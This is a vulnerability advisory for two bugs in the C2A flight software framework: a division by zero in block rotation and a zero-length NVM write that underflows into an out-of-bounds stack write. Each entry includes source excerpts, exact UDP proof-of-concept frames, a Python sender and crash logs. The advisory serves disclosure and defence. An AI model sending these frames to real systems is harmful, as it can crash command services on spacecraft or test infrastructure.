### Overview

- Vendor : ISSL, The University of Tokyo
- Product : C2A core and AOBC NVM partition command
- Entries : 2 independent vulnerability entries

### Batch Summary

This batch contains two independent vulnerabilities in C2A command implementations. The first affects C2A core 3.10.1 at commit e4bd719; the second affects the C2A AOBC NVM partition write command. Both are triggered by ordinary command sequences and terminate the command service before the intended operation completes.

C2A-01: BCE_rotate_block_cmd_() evaluates next_cmd % BCT_get_bc_length(block) without rejecting an empty block. Clearing block 1 sets both its length and command position to zero, activation accepts that state, and the next rotation reaches the zero divisor. Three UDP frames to clear, activate and rotate block 1 produce SIGFPE in the command-dispatch path; the third frame receives no acknowledgement.

C2A-02: Cmd_APP_NVM_PARTITION_WRITE_BYTES() accepts length zero because only lengths greater than APP_NVM_MANAGER_MAX_CMD_DATA_SIZE are rejected and the parameter-length equality check also passes. ENDIAN_memcpy() decrements the zero size_t length to SIZE_MAX, and its copy loop writes outside the destination stack buffer. A 10-byte UDP command selecting partition 0, address 0 and length 0 causes SIGSEGV before the underlying NVM write is reached.

### Entry index

| Entry  | Vulnerability                                             | Standalone report                                      |
| ------ | --------------------------------------------------------- | ------------------------------------------------------ |
| C2A-01 | Empty active block rotation performs modulo by zero       | `entries/C2A-01_empty_block_rotate_divzero/entry.md` |
| C2A-02 | Zero-length NVM write causes an unsigned length underflow | `entries/C2A-02_nvm_zero_length_underflow/entry.md`  |

### C2A-01 — Empty active block rotation performs modulo by zero

Standalone entry and attachments: `entries/C2A-01_empty_block_rotate_divzero/`.

#### Overview

- Vendor : ISSL, The University of Tokyo
- Product : C2A core
- Version : 3.10.1, commit e4bd719
- Vulnerability Class : Division by Zero (CWE-369)

#### Description

A vulnerability was identified in the block-command executor of C2A core (version 3.10.1, commit e4bd719). `BCE_rotate_block_cmd_()` advances `next_cmd` and evaluates `next_cmd % BCT_get_bc_length(block)` without checking that the block contains at least one command. A cleared block has length zero, but it can still be activated because `BCE_activate_block()` accepts the state where the block length equals the current command position, both zero. Three UDP command frames sent to the same service instance are sufficient to clear block 1, activate it and rotate it. The third command raises SIGFPE in the command-dispatch path and terminates the service.

#### Vulnerability details

`TlmCmd/block_command_table.c:438-448` — clearing a block sets its command position to zero and its length to zero:

```c
BCT_ACK BCT_clear_block(const bct_id_t block)
{
  if (block >= BCT_MAX_BLOCKS) return BCT_INVALID_BLOCK_NO;

  block_command_table_.pos.block = block;
  block_command_table_.pos.cmd = 0;
  BCT_set_bc_length_(block, 0);

  BCE_clear_block(block);

  return BCT_SUCCESS;
}
```

`TlmCmd/block_command_executor.c:128-146` — activation compares the zero length with `pos.cmd`, which is also zero, and sets `is_active`:

```c
if (BCT_get_bc_length(block) != block_command_table->pos.cmd)
{
  return BCT_DEFECTIVE_BLOCK;
}

bc_exe_params->is_active = 1;
```

`TlmCmd/block_command_executor.c:226-253` — the rotation path checks only the active flag and a nonzero interval. It then performs the modulo operation without checking the block length:

```c
if (!bc_exe_params->is_active) return CCP_make_cmd_ret_without_err_code(CCP_EXEC_ILLEGAL_CONTEXT);
if (bc_exe_params->rotate.interval == 0) return CCP_make_cmd_ret_without_err_code(CCP_EXEC_ILLEGAL_CONTEXT);

++bc_exe_params->rotate.counter;
if (bc_exe_params->rotate.counter < bc_exe_params->rotate.interval)
{
  BCE_set_bc_exe_params_(block, bc_exe_params);
  return CCP_make_cmd_ret_without_err_code(CCP_EXEC_SUCCESS);
}

bc_exe_params->rotate.counter = 0;

++bc_exe_params->rotate.next_cmd;
bc_exe_params->rotate.next_cmd %= BCT_get_bc_length(block);
```

After activation, `rotate.interval` is 1 and `rotate.next_cmd` is 0, so the first rotation reaches the modulo operation with a zero divisor.

#### PoC

Send the following three raw UDP frames, in order, to the C2A command service on the same instance. Wait for the four-byte acknowledgement after each of the first two frames.

| step | command                       | frame hex        | acknowledgement |
| ---- | ----------------------------- | ---------------- | --------------- |
| 1    | `BCT_CLEAR_BLOCK`, block 1  | `190002000001` | `00000000`    |
| 2    | `BCE_ACTIVATE_BLOCK`        | `1e000000`     | `00000000`    |
| 3    | `BCE_ROTATE_BLOCK`, block 1 | `210002000001` | none            |

Each frame consists of a little-endian command ID, a little-endian parameter length and the parameter bytes. The attached `entries/C2A-01_empty_block_rotate_divzero/poc/step1_clear.bin`, `entries/C2A-01_empty_block_rotate_divzero/poc/step2_activate.bin` and `entries/C2A-01_empty_block_rotate_divzero/poc/step3_rotate.bin` contain exactly these bytes. A minimal sender is:

```python
import socket
import sys
import time

port = int(sys.argv[1])
sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sock.settimeout(1.0)
for path in sys.argv[2:]:
    sock.sendto(open(path, "rb").read(), ("127.0.0.1", port))
    try:
        print(path, sock.recv(4096).hex())
    except socket.timeout:
        print(path, "timeout")
    time.sleep(0.15)
```

Run it with the three files in the listed order:

```bash
python entries/C2A-01_empty_block_rotate_divzero/poc/send_steps.py 22561 entries/C2A-01_empty_block_rotate_divzero/poc/step1_clear.bin entries/C2A-01_empty_block_rotate_divzero/poc/step2_activate.bin entries/C2A-01_empty_block_rotate_divzero/poc/step3_rotate.bin
```

#### Observation

The first two commands return success acknowledgements. No acknowledgement is received for the third, and the process terminates with signal 8:

```json
{
  "commands": [
    {"name": "BCT_CLEAR_BLOCK", "frame_hex": "190002000001", "ack_hex": "00000000"},
    {"name": "BCE_ACTIVATE_BLOCK", "frame_hex": "1e000000", "ack_hex": "00000000"},
    {"name": "BCE_ROTATE_BLOCK", "frame_hex": "210002000001", "ack_hex": null}
  ],
  "returncode": -8,
  "signal": 8
}
```

GDB stops at the `div` instruction in `BCE_rotate_block_cmd_()` with `rdx=0`; the block length returned by `BCT_get_bc_length(1)` is zero. The backtrace passes through `Cmd_BCE_ROTATE_BLOCK`, `CA_execute_cmd`, `PH_dispatch_command` and the UDP command handler, tying the SIGFPE to the third command.

The following capture shows the actual replay and the diagnostic output described above.

![SIGFPE during empty-block rotation](entries/C2A-01_empty_block_rotate_divzero/image/empty_block_rotate_divzero/poc_20261221.png)

#### References

- https://github.com/ut-issl/c2a-core (C2A core upstream)

### C2A-02 — Zero-length NVM write causes an unsigned length underflow

Standalone entry and attachments: `entries/C2A-02_nvm_zero_length_underflow/`.

#### Overview

- Vendor : ISSL, The University of Tokyo
- Product : C2A AOBC NVM partition command implementation
- Vulnerability Class : Integer Underflow (CWE-191), Out-of-bounds Write (CWE-787)

#### Description

A vulnerability was identified in `Cmd_APP_NVM_PARTITION_WRITE_BYTES()` in the C2A AOBC NVM partition command implementation. The command accepts a zero data length because its upper-bound check rejects only lengths greater than `APP_NVM_MANAGER_MAX_CMD_DATA_SIZE`, and its parameter-length equality check also passes at zero. The subsequent `ENDIAN_memcpy()` calls `ENDIAN_conv()`, where `size_t size` is decremented from zero to `SIZE_MAX`; the copy loop then writes outside the destination stack buffer. A single 10-byte UDP command with partition 0, address 0 and length 0 is sufficient. The process terminates with SIGSEGV before reaching the underlying NVM write operation.

#### Vulnerability details

`src_user/Applications/UserDefined/Cdh/non_volatile_memory_partition.c:96-124` — the command parses partition, address and length, checks only the upper bound and total parameter length, then copies into `write_data`:

```c
uint8_t length;
ENDIAN_memcpy(&length, param + param_idx, sizeof(uint8_t));
param_idx += sizeof(uint8_t);
if (length > APP_NVM_MANAGER_MAX_CMD_DATA_SIZE) return CCP_make_cmd_ret_without_err_code(CCP_EXEC_ILLEGAL_PARAMETER);

// The argument is raw, so a size check is required
uint8_t param_len_byte = param_idx + length;
if (CCP_get_param_len(packet) != param_len_byte) return CCP_make_cmd_ret_without_err_code(CCP_EXEC_ILLEGAL_LENGTH);

uint8_t write_data[APP_NVM_MANAGER_MAX_CMD_DATA_SIZE];
ENDIAN_memcpy(write_data, param + param_idx, sizeof(uint8_t) * length);
```

For `length=0`, `param_idx` is 6 and `param_len_byte` is 6, equal to the 6 parameter bytes consumed by partition, address and length. No zero-length rejection occurs.

`Library/endian.c:11-35` — with `IS_LITTLE_ENDIAN` defined by this build, `ENDIAN_memcpy()` calls `ENDIAN_conv()`:

```c
void* ENDIAN_memcpy(void* dest, const void* src, size_t size)
{
#ifdef IS_LITTLE_ENDIAN
  ENDIAN_conv(dest, src, size);
#else
  memcpy(dest, src, size);
#endif

  return dest;
}

void ENDIAN_conv(void* after, const void* before, size_t size)
{
  const uint8_t* bef = (const uint8_t*)before;
  uint8_t* aft = (uint8_t*)after;
  size_t i;

  if (size < 0) return;

  size--;
  for (i = 0; i <= size; i++)
  {
    *(aft + (size - i)) = *(bef + i);
  }
```

`size` is unsigned, so `if (size < 0)` never catches zero. `size--` produces `SIZE_MAX`, and the first iteration writes to `aft[SIZE_MAX]`, immediately before the destination object. Subsequent iterations continue writing toward lower addresses until the process faults.

#### PoC

The 10-byte UDP frame is:

```text
69 00 06 00 00 00 00 00 00 00
```

| offset | field                           | value      |
| ------ | ------------------------------- | ---------- |
| 0-1    | command ID, little endian       | `0x0069` |
| 2-3    | parameter length, little endian | `0x0006` |
| 4      | partition                       | `0`      |
| 5-8    | start address, little endian    | `0`      |
| 9      | data length                     | `0`      |

The attached `entries/C2A-02_nvm_zero_length_underflow/poc/poc.bin` contains the complete frame. Send it once to the command UDP port of the same service instance:

```bash
cd entries/C2A-02_nvm_zero_length_underflow/poc
python3 send_steps.py 22571 poc.bin
```

#### Observation

The service accepts the declared and actual parameter lengths, then exits with signal 11:

```text
[svc] C2A UDP service listening on 22571
[svc] cmd_id=0x0069 declared_param_len=6 actual_bytes=6
```

```json
{
  "frame_hex": "69000600000000000000",
  "frame_len": 10,
  "ack": "timeout",
  "returncode": -11,
  "signal": 11
}
```

GDB confirms `length=0`, `param_idx=6` and `CCP_get_param_len(packet)=6` at the copy call. Before the first write in `ENDIAN_conv`, `size=18446744073709551615` and the destination is `write_data[-1]`. The faulting instruction is `mov %al,(%rdx)`, a write. The crash occurs before `APP_NVM_PARTITION_write_bytes()` is reached.

A control frame with length 1 and one data byte, `6900070000000000000100`, receives `00000000` and the process remains running.

The following capture shows the actual replay and the diagnostic output described above.

![SIGSEGV after the zero-length NVM write underflow](entries/C2A-02_nvm_zero_length_underflow/image/nvm_zero_length_underflow/poc_20261221.png)

#### References

- https://github.com/ut-issl/c2a-core (C2A core and `ENDIAN_conv()` upstream)
